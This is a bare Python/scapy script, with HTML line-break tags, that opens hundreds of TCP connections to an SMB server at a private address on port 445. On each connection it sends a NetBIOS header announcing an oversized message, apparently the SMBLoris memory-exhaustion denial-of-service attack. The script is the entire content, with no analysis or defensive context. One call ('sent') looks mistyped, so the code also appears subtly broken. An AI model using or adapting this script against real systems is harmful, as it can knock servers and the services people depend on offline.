from scapy.all import *<br>
import sys<br>
<br>
p0 = int(sys.argv[1])<br>
<br>
conf.L3socket<br>
conf.L3socket=L3RawSocket<br>
<br>
i = IP()<br>
i.dst = "172.16.16.137"<br>
t = TCP()<br>
t.dport = 445<br>
<br>
for p in range (p0,p0+700):<br>
  print (p)<br>
  t.sport = p<br>
  t.flags = "S"<br>
  <br>
  r = sr1(i/t)<br>
  rt = r[TCP]<br>
  t.ack = rt.seq + 1<br>
  t.flags = "A"<br>
  sbss = '\x00\x01\xff\xff'<br>
  sent(i/t/sbss)<br>